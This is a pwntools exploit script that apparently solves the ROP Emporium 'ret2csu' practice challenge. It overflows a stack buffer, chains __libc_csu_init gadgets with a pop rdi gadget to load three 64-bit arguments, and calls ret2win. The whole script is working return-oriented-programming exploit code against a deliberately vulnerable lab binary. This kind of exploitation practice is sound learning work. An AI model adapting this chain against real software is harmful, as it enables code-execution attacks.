#!/usr/bin/env python3
from pwn import *

# 1. Environment Setup
elf = context.binary = ELF('./ret2csu')
io = process(elf.path)

offset = 40
ret2win_addr = elf.symbols['ret2win']

# --- [ THE FIX: Dynamic Memory-Mapped Pointer Scanner ] ---
# We must find a pointer to '_fini' that resides within a memory-mapped section.
# Searching blindly may yield unmapped addresses (e.g., in .symtab) causing a SIGSEGV.
fini_addr = elf.symbols['_fini']
safe_call_ptr = None

# Iterate through all sections flagged with SHF_ALLOC (loaded into memory at runtime)
for section in elf.sections:
    if section.header.sh_flags & 2:  # 2 is the flag for SHF_ALLOC
        data = section.data()
        idx = data.find(p64(fini_addr))
        if idx != -1:
            safe_call_ptr = section.header.sh_addr + idx
            log.success(f"Found MAPPED pointer to _fini in {section.name} at: {hex(safe_call_ptr)}")
            break

if not safe_call_ptr:
    log.error("Failed to find a safe memory-mapped pointer!")

# 2. Universal Gadgets (__libc_csu_init)
gadget1 = 0x40069a  # pop rbx ; pop rbp ; pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret
gadget2 = 0x400680  # mov rdx, r15 ; mov rsi, r14 ; mov edi, r13d ; call qword ptr [r12+rbx*8]

# Dedicated gadget for the 1st argument (Bypassing the 32-bit truncation in gadget2)
rop = ROP(elf)
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]

# Target parameters required by ret2win
arg1 = 0xdeadbeefdeadbeef
arg2 = 0xcafebabecafebabe
arg3 = 0xd00df00dd00df00d

# 3. Construct the ROP Chain
payload = flat(
    b'A' * offset,
    
    # --- [ Phase 1: ret2csu for Arguments 2 & 3 ] ---
    gadget1,
    0,              # rbx = 0 (prevents call offset)
    1,              # rbp = 1 (satisfies cmp rbx, rbp to prevent infinite loop)
    safe_call_ptr,  # r12 = Safe, memory-mapped dummy call pointer
    0,              # r13 (Truncated to 32-bit, so we ignore it here)
    arg2,           # r14 -> rsi
    arg3,           # r15 -> rdx
    
    # --- [ Phase 2: Execute assignment and safe dummy call ] ---
    gadget2,
    
    # --- [ Phase 3: The 56-byte Junk Slide ] ---
    # Absorbs the stack adjustments: add rsp, 8 and six pops
    0, 0, 0, 0, 0, 0, 0, 
    
    # --- [ Phase 4: Dedicated 64-bit setup for Argument 1 ] ---
    pop_rdi,
    arg1,           # Perfectly loads the 64-bit value into RDI
    
    # --- [ Phase 5: Final Execution ] ---
    ret2win_addr
)

# 4. Trigger Exploit
io.sendlineafter(b'> ', payload)
io.interactive()